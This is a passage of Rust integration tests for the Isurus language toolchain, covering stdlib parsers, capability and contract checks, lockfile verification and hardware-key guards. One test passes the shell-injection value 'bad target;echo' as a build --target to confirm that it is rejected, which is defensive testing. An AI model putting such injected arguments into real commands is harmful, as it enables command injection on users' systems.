    match time_parse_iso8601("1900-02-29T00:00:00Z") {
        Ok(_) => print("bad_leap"),
        Err(_) => print("rejected_1900"),
    }
}
"#;
    let tmp = std::env::temp_dir().join(format!("isurus_v24_stdlib_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec![
        "5",
        "6",
        "ok1",
        "redos_safe",
        "ok_lit",
        "1970-01-01T00:00:00Z",
        "1969-12-31T23:59:59Z",
        "2024-02-29T12:30:00Z",
        "rejected_1900",
    ]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v24_json_csv_toml_stdlib() {
    let src = r##"
mod data_stdlib_v24
pub fn main() uses [IO] {
    match json_parse_i64("-42") {
        Ok(n) => print_i64(n),
        Err(_) => print("bad"),
    }
    match json_parse_i64("01") {
        Ok(_) => print("bad_leading_zero"),
        Err(_) => print("reject_01"),
    }
    match json_parse_i64("42abc") {
        Ok(_) => print("bad_trail"),
        Err(_) => print("reject_trail"),
    }
    match json_obj_get("{\"nested\":{\"name\":\"inner\"},\"name\":\"top\"}", "name") {
        Some(v) => print(v),
        None => print("missing"),
    }
    match csv_parse_field("alice,\"bob, jr.\",\"a\"\"b\",99", 1) {
        Some(v) => print(v),
        None => print("missing"),
    }
    match csv_parse_field("alice,\"bob, jr.\",\"a\"\"b\",99", 2) {
        Some(v) => print(v),
        None => print("missing"),
    }
    let cfg: str = "# comment\ntitle = \"isurus\"\n[server]\nhost = \"127.0.0.1\"\nport = 8080 # inline\n"
    match toml_get(cfg, "", "title") {
        Some(v) => print(v),
        None => print("missing"),
    }
    match toml_get(cfg, "server", "port") {
        Some(v) => print(v),
        None => print("missing"),
    }
    match toml_get(cfg, "server", "missing") {
        Some(_) => print("bad_missing"),
        None => print("none_ok"),
    }
}
"##;
    let tmp = std::env::temp_dir().join(format!("isurus_v24_data_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec![
        "-42",
        "reject_01",
        "reject_trail",
        "top",
        "bob, jr.",
        "a\"b",
        "isurus",
        "8080",
        "none_ok",
    ]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v24_fn_cap_preservation() {
    // 1. Effectful function passed to pure callback parameter must fail E202
    let bad_src = r#"
mod fn_cap_bad
fn loud(x: i64) -> i64 uses [IO] {
    print_i64(x)
    return x
}
fn apply_pure(f: fn(i64) -> i64, x: i64) -> i64 {
    return f(x)
}
pub fn main() uses [IO] {
    let _r: i64 = apply_pure(loud, 7)
}
"#;
    let tmp_bad = std::env::temp_dir().join(format!("isurus_v24_fncap_bad_{}.isr", std::process::id()));
    std::fs::write(&tmp_bad, bad_src).unwrap();
    let chk_bad = Command::new(isurus_bin()).args(["check", tmp_bad.to_str().unwrap()]).output().unwrap();
    let stderr_bad = String::from_utf8_lossy(&chk_bad.stderr);
    assert!(!chk_bad.status.success(), "expected failure for effectful fn in pure slot");
    assert!(stderr_bad.contains("E202_TYPE_MISMATCH"), "stderr:\n{stderr_bad}");
    let _ = std::fs::remove_file(&tmp_bad);

    // 2. Indirect call through `fn(i64) -> i64 uses [IO]` inside pure caller must fail E204
    let bad_call = r#"
mod fn_cap_call_bad
fn invoke_missing_cap(f: fn(i64) -> i64 uses [IO], x: i64) -> i64 {
    return f(x)
}
pub fn main() {
}
"#;
    let tmp_call = std::env::temp_dir().join(format!("isurus_v24_fncap_call_{}.isr", std::process::id()));
    std::fs::write(&tmp_call, bad_call).unwrap();
    let chk_call = Command::new(isurus_bin()).args(["check", tmp_call.to_str().unwrap()]).output().unwrap();
    let stderr_call = String::from_utf8_lossy(&chk_call.stderr);
    assert!(!chk_call.status.success(), "expected E204 for missing cap on indirect call");
    assert!(stderr_call.contains("E204_MISSING_CAPABILITY"), "stderr:\n{stderr_call}");
    let _ = std::fs::remove_file(&tmp_call);

    // 3. Pure fn coerces cleanly into effectful callback slot, and effectful fn runs when cap is present
    let ok_src = r#"
mod fn_cap_ok
fn pure_inc(x: i64) -> i64 {
    return x + 1
}
fn loud(x: i64) -> i64 uses [IO] {
    print_i64(x)
    return x * 2
}
fn apply_io(f: fn(i64) -> i64 uses [IO], x: i64) -> i64 uses [IO] {
    return f(x)
}
pub fn main() uses [IO] {
    print_i64(apply_io(pure_inc, 10))
    print_i64(apply_io(loud, 5))
}
"#;
    let tmp_ok = std::env::temp_dir().join(format!("isurus_v24_fncap_ok_{}.isr", std::process::id()));
    std::fs::write(&tmp_ok, ok_src).unwrap();
    let run_ok = Command::new(isurus_bin()).args(["run", tmp_ok.to_str().unwrap()]).output().unwrap();
    assert!(run_ok.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run_ok.stderr));
    let out = stdout_norm(&run_ok);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["11", "5", "10"]);
    let _ = std::fs::remove_file(&tmp_ok);
}

#[test]
fn v24_static_interval_analysis() {
    let cases = [
        (
            "div_zero",
            "mod iv_div0\npub fn main() {\n    let a: i64 = 5\n    let b: i64 = a - 5\n    let _c: i64 = 10 / b\n}\n",
            "E232_DIV_BY_ZERO",
        ),
        (
            "mod_zero",
            "mod iv_mod0\npub fn main() {\n    let z: i64 = 0\n    let _c: i64 = 9 % z\n}\n",
            "E232_DIV_BY_ZERO",
        ),
        (
            "shift_oob",
            "mod iv_shift\npub fn main() {\n    let n: i64 = 64\n    let _c: i64 = 1 << n\n}\n",
            "E233_SHIFT_OUT_OF_RANGE",
        ),
        (
            "branch_narrow_zero",
            "mod iv_narrow\npub fn main() {\n    let x: i64 = 0\n    if x == 0 {\n        let _c: i64 = 42 / x\n    }\n}\n",
            "E232_DIV_BY_ZERO",
        ),
    ];
    for (name, src, expected) in cases {
        let tmp = std::env::temp_dir().join(format!("isurus_v24_iv_{name}_{}.isr", std::process::id()));
        std::fs::write(&tmp, src).unwrap();
        let out = Command::new(isurus_bin()).args(["check", tmp.to_str().unwrap()]).output().unwrap();
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(!out.status.success(), "{name}: expected failure");
        assert!(stderr.contains(expected), "{name}: expected {expected}, got:\n{stderr}");
        let _ = std::fs::remove_file(&tmp);
    }

    let loop_ok = r#"
mod iv_loop_ok
pub fn main() uses [IO] {
    let mut d: i64 = 0
    let mut i: i64 = 0
    while i < 1 {
        d = 2
        let q: i64 = 10 / d
        print_i64(q)
        i = i + 1
    }
}
"#;
    let tmp_ok = std::env::temp_dir().join(format!("isurus_v24_iv_loop_ok_{}.isr", std::process::id()));
    std::fs::write(&tmp_ok, loop_ok).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp_ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(stdout_norm(&run).trim(), "5");
    let _ = std::fs::remove_file(&tmp_ok);
}

#[test]
fn v24_deep_container_rc_hygiene() {
    let src = r#"
mod deep_rc_v24
fn run_nested() -> i64 {
    let mut inner: vec[i64] = [10, 20]
    inner.push(30)
    let mut outer: vec[vec[i64]] = [inner]
    let outer_copy = outer
    let extra: vec[i64] = [40, 50]
    outer.push(extra)
    let a = outer.len()
    let b = outer_copy.len()

    let mut m = map[i64, vec[i64]]()
    let v1: vec[i64] = [1, 2]
    let v2: vec[i64] = [3, 4]
    m.set(1, v1)
    m.set(1, v2)
    let c = m.len()
    return a * 100 + b * 10 + c
}
pub fn main() uses [IO] {
    print_i64(run_nested())
    print_i64(rc_live())
}
"#;
    let tmp = std::env::temp_dir().join(format!("isurus_v24_deeprc_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["211", "0"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v26_str_perceus_rc() {
    let src = r#"
mod v26_str_rc
fn make_and_drop() -> i64 {
    let a: str = str_concat("hello ", "isurus")
    let b: str = a
    let mut c: str = str_trim("  world  ")
    c = str_concat(c, "!")
    c = c
    let lit: str = "static literal"
    let lit2: str = lit
    return str_len(b) + str_len(c) + str_len(lit2)
}
pub fn main() uses [IO] {
    print_i64(make_and_drop())
    print_i64(str_rc_live())
}
"#;
    let tmp = std::env::temp_dir().join(format!("isurus_v26_str_rc_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["32", "0"]);
}

#[test]
fn v26_stdlib_gaps() {
    let dir = std::env::temp_dir().join(format!("isurus_v26_dir_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("beta.txt"), "b").unwrap();
    std::fs::write(dir.join("alpha.txt"), "a").unwrap();
    let dir_escaped = dir.to_string_lossy().replace('\\', "/");

    let src = format!(
        r#"
mod v26_stdlib_gaps
pub fn main() uses [IO, FS.Read] {{
    print(csv_escape_field("plain"))
    print(csv_escape_field("a, \"b\""))
    print(toml_encode_str("hi\t\"isurus\""))
    print(time_format_tz(0, 0))
    print(time_format_tz(0, 420))
    print(time_format_tz(0, -300))
    if http_route_match("/users/:id/posts", "/users/42/posts?sort=asc") {{ print("route_param_ok") }} else {{ print("bad") }}
    if http_route_match("/static/*", "/static/css/app.css") {{ print("route_wild_ok") }} else {{ print("bad") }}
    if http_route_match("/users/:id", "/users/42/extra") {{ print("bad") }} else {{ print("route_reject_ok") }}
    print(ws_accept_key("dGhlIHNhbXBsZSBub25jZQ=="))
    match fs_list_dir("{dir_escaped}") {{
        Ok(listing) => print(listing),
        Err(e) => print(e),
    }}
}}
"#
    );
    let tmp = std::env::temp_dir().join(format!("isurus_v26_stdlib_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    let _ = std::fs::remove_file(&tmp);
    let _ = std::fs::remove_dir_all(&dir);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec![
        "plain",
        "\"a, \"\"b\"\"\"",
        "\"hi\\t\\\"isurus\\\"\"",
        "1970-01-01T00:00:00Z",
        "1970-01-01T07:00:00+07:00",
        "1969-12-31T19:00:00-05:00",
        "route_param_ok",
        "route_wild_ok",
        "route_reject_ok",
        "s3pPLMBiTxaQ9kYGzzhZRbK+xOo=",
        "alpha.txt",
        "beta.txt",
    ]);
}

#[test]
fn v24_async_io_reactor() {
    let src = r#"
mod reactor_v24
pub fn main() uses [IO, Net.Listen] {
    let ls: i64 = tcp_listen(0)
    let rx: i64 = reactor_new()
    if ls >= 0 && rx >= 0 {
        let a: i64 = reactor_add(rx, ls, 1)
        let p: i64 = reactor_poll(rx, 25)
        let d: i64 = reactor_del(rx, ls)
        reactor_close(rx)
        tcp_close(ls)
        print_i64(a)
        print_i64(p)
        print_i64(d)
    } else {
        print("reactor_init_err")
    }
}
"#;
    let tmp = std::env::temp_dir().join(format!("isurus_v24_reactor_{}.isr", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["0", "0", "0"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v24_static_traits_and_errors() {
    let ok_src = r#"
mod traits_ok
struct User {
    name: str,
}
trait Greet {
    fn greet(self: User) -> str
}
impl Greet for User {
    fn greet(self: User) -> str {
        return self.name
    }
}
pub fn main() uses [IO] {
    let u = User { name: "Ada" }
    print(u.greet())
}
"#;
    let tmp_ok = std::env::temp_dir().join(format!("isurus_v24_trait_ok_{}.isr", std::process::id()));
    std::fs::write(&tmp_ok, ok_src).unwrap();
    let run = Command::new(isurus_bin()).args(["run", tmp_ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(stdout_norm(&run).trim(), "Ada");
    let _ = std::fs::remove_file(&tmp_ok);

    let err_cases = [
        (
            "missing",
            "mod t_miss\nstruct A { x: i64 }\ntrait Foo { fn bar(a: A) -> i64 }\nimpl Foo for A {}\npub fn main() {}\n",
            "E229_MISSING_TRAIT_IMPL",
        ),
        (
            "sig_mismatch",
            "mod t_sig\nstruct A { x: i64 }\ntrait Foo { fn bar(a: A) -> i64 }\nimpl Foo for A { fn bar(a: A) -> str { return \"no\" } }\npub fn main() {}\n",
            "E230_TRAIT_SIG_MISMATCH",
        ),
        (
            "dup_impl",
            "mod t_dup\nstruct A { x: i64 }\ntrait Foo { fn bar(a: A) -> i64 }\nimpl Foo for A { fn bar(a: A) -> i64 { return a.x } }\nimpl Foo for A { fn bar(a: A) -> i64 { return a.x } }\npub fn main() {}\n",
            "E231_DUPLICATE_TRAIT_IMPL",
        ),
    ];
    for (name, src, expected) in err_cases {
        let tmp = std::env::temp_dir().join(format!("isurus_v24_trait_{name}_{}.isr", std::process::id()));
        std::fs::write(&tmp, src).unwrap();
        let chk = Command::new(isurus_bin()).args(["check", tmp.to_str().unwrap()]).output().unwrap();
        let stderr = String::from_utf8_lossy(&chk.stderr);
        assert!(!chk.status.success(), "{name}: expected failure");
        assert!(stderr.contains(expected), "{name}: expected {expected}, got:\n{stderr}");
        let _ = std::fs::remove_file(&tmp);
    }
}

#[test]
fn v25_cross_compile_target_validation() {
    let bin = env!("CARGO_BIN_EXE_isurus");
    let dir = std::env::temp_dir().join(format!("isurus_cross_target_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let src = dir.join("main.isr");
    std::fs::write(&src, "mod hello\n\npub fn main() -> i64\n    uses [IO]\n{\n    print(\"hello from Isurus v0.1\")\n    return 0\n}\n").unwrap();
    let out = dir.join("out_bin");

    // Empty target triple must be rejected
    let res = std::process::Command::new(bin)
        .args(["build", src.to_str().unwrap(), "--target=", "-o", out.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!res.status.success(), "expected empty --target to fail");
    let stderr = String::from_utf8_lossy(&res.stderr);
    assert!(stderr.contains("invalid --target value"), "unexpected stderr: {}", stderr);

    // Unsafe target triple with shell/whitespace chars must be rejected
    let res2 = std::process::Command::new(bin)
        .args(["build", src.to_str().unwrap(), "--target", "bad target;echo", "-o", out.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!res2.status.success(), "expected unsafe --target to fail");
    let stderr2 = String::from_utf8_lossy(&res2.stderr);
    assert!(stderr2.contains("invalid --target value"), "unexpected stderr2: {}", stderr2);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_contract_static_prover() {
    let dir = std::env::temp_dir().join(format!("isurus_contract_prover_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // E234: call site statically violates pre-contract
    let e234 = dir.join("e234.isr");
    std::fs::write(
        &e234,
        r#"mod e234
fn need_pos(x: i64) -> i64 pre x > 0 {
    return x
}
fn main() -> i64 {
    return need_pos(-3)
}
"#,
    )
    .unwrap();
    let out = Command::new(isurus_bin()).args(["check", e234.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    assert!(
        String::from_utf8_lossy(&out.stderr).contains("E234_PRECONDITION_VIOLATED"),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    // E235: return value statically violates post-contract
    let e235 = dir.join("e235.isr");
    std::fs::write(
        &e235,
        r#"mod e235
fn always_pos() -> i64 post(r) => r > 0 {
    return 0
}
fn main() -> i64 {
    return always_pos()
}
"#,
    )
    .unwrap();
    let out2 = Command::new(isurus_bin()).args(["check", e235.to_str().unwrap()]).output().unwrap();
    assert!(!out2.status.success());
    assert!(
        String::from_utf8_lossy(&out2.stderr).contains("E235_POSTCONDITION_VIOLATED"),
        "stderr: {}",
        String::from_utf8_lossy(&out2.stderr)
    );

    // E236: contradictory pre-contract
    let e236 = dir.join("e236.isr");
    std::fs::write(
        &e236,
        r#"mod e236
fn impossible(x: i64) -> i64 pre x > 10 pre x < 5 {
    return x
}
fn main() -> i64 {
    return 0
}
"#,
    )
    .unwrap();
    let out3 = Command::new(isurus_bin()).args(["check", e236.to_str().unwrap()]).output().unwrap();
    assert!(!out3.status.success());
    assert!(
        String::from_utf8_lossy(&out3.stderr).contains("E236_CONTRADICTORY_PRE"),
        "stderr: {}",
        String::from_utf8_lossy(&out3.stderr)
    );

    // Valid call + valid return must pass cleanly
    let ok = dir.join("ok.isr");
    std::fs::write(
        &ok,
        r#"mod ok
fn safe_pos(x: i64) -> i64 pre x > 0 post(r) => r > 0 {
    return x
}
fn main() -> i64 {
    return safe_pos(7)
}
"#,
    )
    .unwrap();
    let out4 = Command::new(isurus_bin()).args(["check", ok.to_str().unwrap()]).output().unwrap();
    assert!(out4.status.success(), "stderr: {}", String::from_utf8_lossy(&out4.stderr));

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_lockfile_verify_checksums() {
    let dir = std::env::temp_dir().join(format!("isurus_lock_verify_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let dep = dir.join("helper.isr");
    std::fs::write(&dep, "mod helper\n\npub fn add1(x: i64) -> i64 {\n    return x + 1\n}\n").unwrap();
    let entry = dir.join("main.isr");
    std::fs::write(&entry, "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let manifest = dir.join("isurus.toml");
    std::fs::write(
        &manifest,
        "[package]\nname = \"demo\"\nversion = \"0.1.0\"\nentry = \"main.isr\"\n\n[dependencies]\nhelper = \"helper.isr\"\n",
    )
    .unwrap();

    // 1. Generate isurus.lock
    let gen = Command::new(isurus_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(gen.status.success(), "lock failed: {}", String::from_utf8_lossy(&gen.stderr));

    // 2. Verify passes cleanly
    let ok = Command::new(isurus_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(ok.status.success(), "lock --check failed: {}", String::from_utf8_lossy(&ok.stderr));

    // 3. Modify dep -> E241_PKG_CHECKSUM_MISMATCH
    std::fs::write(&dep, "mod helper\n\npub fn add1(x: i64) -> i64 {\n    return x + 2\n}\n").unwrap();
    let bad_sum = Command::new(isurus_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_sum.status.success());
    assert!(
        String::from_utf8_lossy(&bad_sum.stderr).contains("E241_PKG_CHECKSUM_MISMATCH"),
        "stderr: {}",
        String::from_utf8_lossy(&bad_sum.stderr)
    );

    // 4. Corrupt isurus.lock -> E243_PKG_INVALID_LOCKFILE
    std::fs::write(dir.join("isurus.lock"), "[[dependency]]\nname = \"helper\"\nhash = \"notahash\"\n").unwrap();
    let bad_lock = Command::new(isurus_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_lock.status.success());
    assert!(
        String::from_utf8_lossy(&bad_lock.stderr).contains("E243_PKG_INVALID_LOCKFILE"),
        "stderr: {}",
        String::from_utf8_lossy(&bad_lock.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_hardware_key_guards() {
    let dir = std::env::temp_dir().join(format!("isurus_hwkey_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // E244: hwkey_export is always statically forbidden
    let e244 = dir.join("e244.isr");
    std::fs::write(
        &e244,
        "mod e244\nfn main() -> str uses [Crypto.HardwareKey] {\n    return hwkey_export(1)\n}\n",
    )
    .unwrap();
    let out = Command::new(isurus_bin()).args(["check", e244.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    assert!(
        String::from_utf8_lossy(&out.stderr).contains("E244_HWKEY_EXPORT_FORBIDDEN"),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    // E246: raw env_get origin forbidden
    let e246 = dir.join("e246.isr");
    std::fs::write(
        &e246,
        "mod e246\nfn main() -> i64 uses [Crypto.HardwareKey, Env] {\n    let _ = hwkey_open(env_get(\"KEY_ID\"))\n    return 0\n}\n",
    )
    .unwrap();
    let out2 = Command::new(isurus_bin()).args(["check", e246.to_str().unwrap()]).output().unwrap();
    assert!(!out2.status.success());
    assert!(
        String::from_utf8_lossy(&out2.stderr).contains("E246_HWKEY_RAW_ENV_ORIGIN"),
        "stderr: {}",
        String::from_utf8_lossy(&out2.stderr)
    );

    // E204: missing Crypto.HardwareKey capability
    let e204 = dir.join("e204.isr");
    std::fs::write(
        &e204,
        "mod e204\nfn main() -> i64 {\n    let _ = hwkey_open(\"dev-key\")\n    return 0\n}\n",
    )
    .unwrap();
    let out3 = Command::new(isurus_bin()).args(["check", e204.to_str().unwrap()]).output().unwrap();
    assert!(!out3.status.success());
    assert!(
        String::from_utf8_lossy(&out3.stderr).contains("E204_MISSING_CAPABILITY"),
        "stderr: {}",
        String::from_utf8_lossy(&out3.stderr)
    );

    // Runtime fail-closed E245_HWKEY_BACKEND_UNAVAILABLE
    let rt = dir.join("rt.isr");
    std::fs::write(
        &rt,
        r#"mod rt
fn main() -> i64 uses [Crypto.HardwareKey, IO] {
    match hwkey_open("dev-key") {
        Ok(h) => {
            hwkey_close(h)
            return 0
        }
        Err(e) => {
            print(e)
            return 0
        }
    }
}
"#,
    )
    .unwrap();
    let out4 = Command::new(isurus_bin()).args(["run", rt.to_str().unwrap()]).output().unwrap();
    assert!(out4.status.success(), "stderr: {}", String::from_utf8_lossy(&out4.stderr));
    let stdout4 = String::from_utf8_lossy(&out4.stdout);
    assert!(
        stdout4.contains("E245_HWKEY_BACKEND_UNAVAILABLE"),
        "stdout: {}",
        stdout4
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_pkg_version_conflict() {
    let dir = std::env::temp_dir().join(format!("isurus_pkg_conflict_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let dep_dir = dir.join("deps").join("mathlib");
    std::fs::create_dir_all(&dep_dir).unwrap();

    let dep_src = dep_dir.join("lib.isr");
    std::fs::write(&dep_src, "mod mathlib\n\npub fn one() -> i64 {\n    return 1\n}\n").unwrap();
    let dep_manifest = dep_dir.join("isurus.toml");
    std::fs::write(&dep_manifest, "[package]\nname = \"mathlib\"\nversion = \"1.0.0\"\nentry = \"lib.isr\"\n").unwrap();

    let entry = dir.join("main.isr");
    std::fs::write(&entry, "mod main\n\nfn main() -> i64 {\n    return 0\n}\n").unwrap();
    let manifest = dir.join("isurus.toml");
    std::fs::write(
        &manifest,
        "[package]\nname = \"app\"\nversion = \"0.1.0\"\nentry = \"main.isr\"\n\n[dependencies]\nmathlib = \"deps/mathlib/lib.isr\"\n",
    )
    .unwrap();

    // 1. Generate lockfile (records version = "1.0.0")
    let gen = Command::new(isurus_bin())
        .args(["lock", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(gen.status.success(), "lock failed: {}", String::from_utf8_lossy(&gen.stderr));

    // 2. Bump dep manifest version without re-locking -> E242_PKG_VERSION_CONFLICT
    std::fs::write(&dep_manifest, "[package]\nname = \"mathlib\"\nversion = \"2.0.0\"\nentry = \"lib.isr\"\n").unwrap();
    let conflict = Command::new(isurus_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!conflict.status.success());
    assert!(
        String::from_utf8_lossy(&conflict.stderr).contains("E242_PKG_VERSION_CONFLICT"),
        "stderr: {}",
        String::from_utf8_lossy(&conflict.stderr)
    );

    // 3. Duplicate conflicting lockfile entries -> E242_PKG_VERSION_CONFLICT
    let h1 = "fnv1a64:0123456789abcdef";
    let h2 = "fnv1a64:fedcba9876543210";
    std::fs::write(
        dir.join("isurus.lock"),
        format!(
            "[[dependency]]\nname = \"mathlib\"\npath = \"deps/mathlib/lib.isr\"\nversion = \"1.0.0\"\nhash = \"{}\"\n\n[[dependency]]\nname = \"mathlib\"\npath = \"deps/mathlib/lib.isr\"\nversion = \"2.0.0\"\nhash = \"{}\"\n",
            h1, h2
        ),
    )
    .unwrap();
    let dup = Command::new(isurus_bin())
        .args(["lock", "--check", "--manifest", manifest.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!dup.status.success());
    assert!(
        String::from_utf8_lossy(&dup.stderr).contains("E242_PKG_VERSION_CONFLICT"),
        "stderr: {}",
        String::from_utf8_lossy(&dup.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_closures_and_capture_safety() {
    let dir = std::env::temp_dir().join(format!("isurus_closures_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // 1. Runnable non-capturing closure
    let ok = dir.join("ok.isr");
    std::fs::write(
        &ok,
        r#"mod closure_ok
fn main() -> i64 uses [IO] {
    let inc: fn(i64) -> i64 = fn(x: i64) -> i64 {
        return x + 1
    }
    print_i64(inc(41))
    return 0
}
"#,
    )
    .unwrap();
    let run = Command::new(isurus_bin()).args(["run", ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr: {}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(String::from_utf8_lossy(&run.stdout).trim(), "42");

    // 2. E237: capturing an already-moved linear struct
    let e237 = dir.join("e237.isr");
    std::fs::write(
        &e237,
        r#"mod e237
linear struct Token { id: i64 }
fn consume(t: Token) -> i64 {
    return t.id
}
fn main() -> i64 {
    let tok = Token { id: 7 }
    let _ = consume(tok)
    let _ = fn() -> i64 {
        return tok.id
    }
    return 0
}
"#,
    )
    .unwrap();
    let out237 = Command::new(isurus_bin()).args(["check", e237.to_str().unwrap()]).output().unwrap();
    assert!(!out237.status.success());
    assert!(
        String::from_utf8_lossy(&out237.stderr).contains("E237_CLOSURE_CAPTURE_MOVE"),
        "stderr: {}",
        String::from_utf8_lossy(&out237.stderr)
    );

    // 3. E238: spawning a closure capturing non-Send vec
    let e238 = dir.join("e238.isr");
    std::fs::write(
        &e238,
        r#"mod e238
fn main() -> i64 {
    let v = [1, 2, 3]
    let f = fn() -> i64 {
        return v.len()
    }
    spawn f()
    return 0
}
"#,
    )
    .unwrap();
    let out238 = Command::new(isurus_bin()).args(["check", e238.to_str().unwrap()]).output().unwrap();
    assert!(!out238.status.success());
    assert!(
        String::from_utf8_lossy(&out238.stderr).contains("E238_CLOSURE_NON_SEND_CAPTURE"),
        "stderr: {}",
        String::from_utf8_lossy(&out238.stderr)
    );

    // 4. E239: closure capability exceeds enclosing function scope
    let e239 = dir.join("e239.isr");
    std::fs::write(
        &e239,
        r#"mod e239
fn main() -> i64 {
    let _ = fn() -> i64 uses [Net.Http] {
        return 0
    }
    return 0
}
"#,
    )
    .unwrap();
    let out239 = Command::new(isurus_bin()).args(["check", e239.to_str().unwrap()]).output().unwrap();
    assert!(!out239.status.success());
    assert!(
        String::from_utf8_lossy(&out239.stderr).contains("E239_CLOSURE_CAP_ESCAPE"),
        "stderr: {}",
        String::from_utf8_lossy(&out239.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v25_smt_prove_emit_and_verify() {
    let dir = std::env::temp_dir().join(format!("isurus_v25_prove_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&dir);

    let f = dir.join("clamp.isr");
    std::fs::write(
        &f,
        r#"mod clamp
pub fn clamp_port(port: i64) -> i64
    pre port >= 0
    post (out) => out >= 1 && out <= 65535
{
    if port < 1 {
        return 1
    }
    if port > 65535 {
        return 65535
    }
    return port
}
fn main() -> i64 { return 0 }
"#,
    )
    .unwrap();

    // 1. Emit SMT-LIB2 proof obligation (works without Z3 installed)
    let smt = Command::new(isurus_bin())
        .args(["prove", "--emit-smt2", "--fn", "clamp_port", f.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(smt.status.success(), "stderr:\n{}", String::from_utf8_lossy(&smt.stderr));
    let smt_out = String::from_utf8_lossy(&smt.stdout);
    assert!(smt_out.contains("(declare-const v_port Int)"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(assert (>= v_port 0))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(ite (< v_port 1) 1 (ite (> v_port 65535) 65535 v_port))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(assert (not (and (>= __isurus_result 1) (<= __isurus_result 65535))))"), "smt:\n{smt_out}");
    assert!(smt_out.contains("(check-sat)"));

